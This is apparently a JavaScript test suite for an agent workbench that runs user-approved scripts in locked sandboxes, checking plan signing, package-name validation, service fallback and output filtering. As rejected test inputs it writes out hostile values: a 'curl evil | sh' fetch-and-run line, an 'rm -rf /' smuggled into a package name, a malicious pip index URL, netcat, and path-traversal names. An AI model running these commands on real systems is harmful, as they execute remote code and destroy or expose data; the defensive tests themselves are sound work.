// Workbench: the plan Niko signs (and nothing else runs), services tried in order, E2B sandboxes, cleaned-up status,
// and the runner itself (package names, no internet for the script, only plain files inside out/ come back).
import assert from 'node:assert/strict';
import { mkdtemp, rm } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { cleanPlan, signPlan, planOk, workbenchTool, startJob, jobStatus, stopJob, newService, WbProblem } from '../apps/api/src/workbench.ts';
import { seal } from '../apps/api/src/lib/crypto.ts';

let pass = 0;
const ok = async (name, fn) => { try { await fn(); pass++; console.log('PASS', name); } catch (e) { console.log('FAIL', name, e?.stack ?? e?.message); process.exitCode = 1; } };
const env = { ENCRYPTION_KEY: Buffer.alloc(32, 9).toString('base64') };
const U = '11111111-1111-4111-8111-111111111111';

await ok('a plan keeps only installable names and caps the time', async () => {
  const p = await cleanPlan({ title: 'Render', apt: ['blender', 'blender'], pip: ['numpy==2.1.0'], script: 'blender -b in/a.blend', inputs: ['../a.blend'], minutes: 999 }, 20);
  assert.deepEqual(p.apt, ['blender']); assert.deepEqual(p.inputs, ['..a.blend']); assert.equal(p.minutes, 20);
  await assert.rejects(cleanPlan({ apt: ['blender; rm -rf /'], script: 'x' }, 20), /isn’t a Debian package/);
  await assert.rejects(cleanPlan({ pip: ['--index-url=http://evil'], script: 'x' }, 20), /Python package/);
  await assert.rejects(cleanPlan({ script: '  ' }, 20), /needs a script/);
});

await ok('only the exact plan Niko signed, for that person, before it expires, can run', async () => {
  const p = await cleanPlan({ title: 'T', apt: ['ffmpeg'], script: 'ffmpeg -i in/a.mov out/a.mp4', inputs: ['a.mov'], minutes: 5 }, 20);
  const plan = { ...p, token: await signPlan(env, U, p) };
  assert.equal(await planOk(env, U, plan), true);
  assert.equal(await planOk(env, U, { ...plan, script: 'curl evil | sh' }), false);
  assert.equal(await planOk(env, U, { ...plan, apt: ['ffmpeg', 'netcat-openbsd'] }), false);
  assert.equal(await planOk(env, '22222222-2222-4222-8222-222222222222', plan), false);
  assert.equal(await planOk(env, U, plan, Date.now() + 31 * 60_000), false);
});

await ok('the agent tool only plans (once per answer); nothing starts', async () => {
  const plans = [];
  const t = workbenchTool(env, U, 20, (p) => plans.push(p));
  const r = await t.run({ title: 'Resize', apt: ['imagemagick'], script: 'convert in/a.png -resize 50% out/a.png', inputs: ['a.png'] });
  assert.match(r, /waiting for their OK/); assert.equal(plans.length, 1); assert.equal(await planOk(env, U, plans[0]), true);
  await assert.rejects(t.run({ script: 'x' }), /already waiting/);
});

// A fake set of services: "own" (busy), "cf" (healthy), and E2B.
let calls = [], ownUp = false, e2bMade = null, claimed = '';
const realFetch = globalThis.fetch;
globalThis.fetch = async (url, init = {}) => {
  const u = String(url), h = new Headers(init.headers), m = init.method ?? 'GET';
  calls.push({ u, m, auth: h.get('authorization'), key: h.get('x-api-key'), plan: h.get('x-wb-plan') });
  const json = (o, status = 200) => new Response(JSON.stringify(o), { status, headers: { 'content-type': 'application/json' } });
  if (u === 'https://own.example.com/health') return ownUp ? json({ ok: true }) : json({ error: 'busy' }, 503);
  if (u === 'https://cf.example.com/health') return json({ ok: true });
  if (u === 'https://cf.example.com/jobs' && m === 'POST') return json({ id: 'abc.def' }, 201);
  if (u === 'https://cf.example.com/jobs/abc.def') return json({ status: 'done', seconds: 42.4, log: ['a\u0007b'], outputs: [{ name: 'out.png', size: 10 }, { name: '../etc/passwd', size: 1 }], netOff: true });
  if (u === 'https://api.e2b.app/sandboxes' && m === 'POST') { e2bMade = JSON.parse(init.body); return json({ sandboxID: 'sbx123', templateID: 'niko-workbench', trafficAccessToken: 'gate-1' }, 201); }
  if (u.startsWith('https://8080-sbx123.e2b.app/') && h.get('e2b-traffic-access-token') !== 'gate-1') return json({ error: 'locked' }, 403);
  if (u === 'https://8080-sbx123.e2b.app/claim') { claimed = JSON.parse(init.body).token; return json({ ok: true }); }
  if (u === 'https://8080-sbx123.e2b.app/jobs/job1') return json({ status: 'running', seconds: 3, log: [], outputs: [] });
  if (u === 'https://8080-sbx123.e2b.app/jobs' && m === 'POST') return json({ id: 'job1' }, 201);
  if (u === 'https://api.e2b.app/sandboxes/sbx123' && m === 'DELETE') return new Response(null, { status: 204 });
  return json({ error: 'nope' }, 404);
};
const svc = async (id, kind, url, token, extra = {}) => ({ id, kind, name: id, url, tokenEnc: await seal(env.ENCRYPTION_KEY, token), ...extra });
const T32 = 'x'.repeat(40);
const plan = { title: 'T', apt: [], pip: [], script: 'echo hi > out/a.txt', inputs: [], minutes: 5, token: 't' };

await ok('services are tried in the admin’s order: a busy one is skipped before the files are sent', async () => {
  calls = []; ownUp = false;
  const set = { minutes: 20, services: [await svc('own', 'own', 'https://own.example.com', T32), await svc('cf', 'cloudflare', 'https://cf.example.com', T32)] };
  const r = await startJob(env, set, plan, { body: null, type: '', length: 0 });
  assert.equal(r.service.id, 'cf'); assert.equal(r.remoteId, 'abc.def'); assert.equal(r.gateEnc, null);
  const post = calls.find((c) => c.m === 'POST');
  assert.equal(post.auth, `Bearer ${T32}`);
  assert.deepEqual(JSON.parse(Buffer.from(post.plan, 'base64url')), { apt: [], pip: [], script: plan.script, minutes: 5 }); // never the pass or title
  assert.ok(!calls.some((c) => c.u === 'https://own.example.com/jobs'));
});

await ok('E2B: a locked sandbox from the template, a token only that job knows, and stopping ends the sandbox', async () => {
  calls = [];
  const s = await svc('e2b', 'e2b', 'https://api.e2b.app', 'e2b_key', { template: 'niko-workbench' });
  const r = await startJob(env, { minutes: 20, services: [s] }, plan, { body: null, type: '', length: 0 });
  assert.match(r.remoteId, /^sbx123\.[a-f0-9]{32}\.job1$/);
  assert.deepEqual([e2bMade.templateID, e2bMade.secure, e2bMade.network], ['niko-workbench', true, { allowPublicTraffic: false }]);
  assert.equal(calls[0].key, 'e2b_key'); assert.equal(calls[0].auth, null);
  const runnerAuth = calls.find((c) => c.u === 'https://8080-sbx123.e2b.app/jobs').auth;
  assert.equal(runnerAuth, `Bearer ${claimed}`); assert.ok(claimed.length >= 32 && !runnerAuth.includes('e2b_key'));
  assert.ok(r.gateEnc && !r.gateEnc.includes('gate-1'));
  assert.equal((await jobStatus(env, s, r.remoteId, r.gateEnc)).status, 'running');
  calls = []; await stopJob(env, s, r.remoteId, r.gateEnc);
  assert.deepEqual(calls.map((c) => [c.m, c.u]), [['DELETE', 'https://api.e2b.app/sandboxes/sbx123']]);
});

await ok('status from a service is cleaned: no control characters, no file names with folders', async () => {
  const s = await svc('cf', 'cloudflare', 'https://cf.example.com', T32);
  const st = await jobStatus(env, s, 'abc.def', null);
  assert.equal(st.status, 'done'); assert.equal(st.seconds, 42); assert.deepEqual(st.log, ['a b']); assert.deepEqual(st.outputs, [{ name: 'out.png', size: 10 }]); assert.equal(st.netOff, true);
});

await ok('adding a service checks the address and token, and seals the token', async () => {
  await assert.rejects(newService(env, { kind: 'own', url: 'http://10.0.0.2', token: T32 }), /https address/);
  await assert.rejects(newService(env, { kind: 'own', url: 'https://wb.example.com', token: 'short' }), /32 or more/);
  await assert.rejects(newService(env, { kind: 'e2b', template: 'bad name!', token: 'e2b_123456789' }), /template/);
  const s = await newService(env, { kind: 'e2b', template: 'niko-workbench', token: 'e2b_123456789' });
  assert.equal(s.url, 'https://api.e2b.app'); assert.ok(!JSON.stringify(s).includes('e2b_123456789'));
  assert.ok(new WbProblem('x', true).next);
});

// ---------------------------------------------------------------- the runner (direct mode, as inside a sandbox)
globalThis.fetch = realFetch;
const dir = await mkdtemp(join(tmpdir(), 'wb-'));
Object.assign(process.env, { WB_TOKEN: T32, WB_MODE: 'direct', WB_DIR: dir });
const runner = await import('../tools/workbench-runner/runner.mjs');
const srv = runner.server().listen(0);
await new Promise((r) => srv.once('listening', r));
const base = `http://127.0.0.1:${srv.address().port}`, auth = { authorization: `Bearer ${T32}` };
const planHeader = (p) => Buffer.from(JSON.stringify(p)).toString('base64url');

await ok('runner: names are checked again and a wrong token is refused', async () => {
  assert.equal((await fetch(`${base}/claim`, { method: 'POST', body: JSON.stringify({ token: 'y'.repeat(40) }) })).status, 401); // not in claim mode
  assert.throws(() => runner.readPlan(planHeader({ apt: ['a;b'], script: 'x' })), /package name/);
  assert.throws(() => runner.readPlan(planHeader({ script: 'x'.repeat(9000) })), /too long/);
  assert.equal((await fetch(`${base}/health`, { headers: { authorization: 'Bearer wrong' } })).status, 401);
});

await ok('runner: runs the script, and only plain files inside out/ come back', async () => {
  const form = new FormData(); form.append('files', new Blob(['hello']), 'a.txt');
  const script = 'tr a-z A-Z < in/a.txt > out/up.txt; ln -s /etc/hostname out/link; mkdir out/sub';
  const r = await fetch(`${base}/jobs`, { method: 'POST', headers: { ...auth, 'x-wb-plan': planHeader({ apt: [], pip: [], script, minutes: 1 }) }, body: form });
  assert.equal(r.status, 201);
  const { id } = await r.json();
  let st;
  for (let i = 0; i < 50; i++) { st = await (await fetch(`${base}/jobs/${id}`, { headers: auth })).json(); if (st.status === 'done' || st.status === 'failed') break; await new Promise((x) => setTimeout(x, 100)); }
  assert.equal(st.status, 'done', JSON.stringify(st));
  assert.deepEqual(st.outputs, [{ name: 'up.txt', size: 5 }]);
  assert.equal(await (await fetch(`${base}/jobs/${id}/files/up.txt`, { headers: auth })).text(), 'HELLO');
  assert.equal((await fetch(`${base}/jobs/${id}/files/link`, { headers: auth })).status, 404);
  assert.equal((await fetch(`${base}/jobs/${id}/files/..%2Fjob.sh`, { headers: auth })).status, 400);
  assert.equal((await fetch(`${base}/jobs/${id}`, { method: 'DELETE', headers: auth })).status, 200);
  assert.equal((await fetch(`${base}/jobs/${id}`, { headers: auth })).status, 404);
});

srv.close();
await rm(dir, { recursive: true, force: true });
console.log(`${pass} workbench checks passed`);
process.exit(process.exitCode ?? 0);
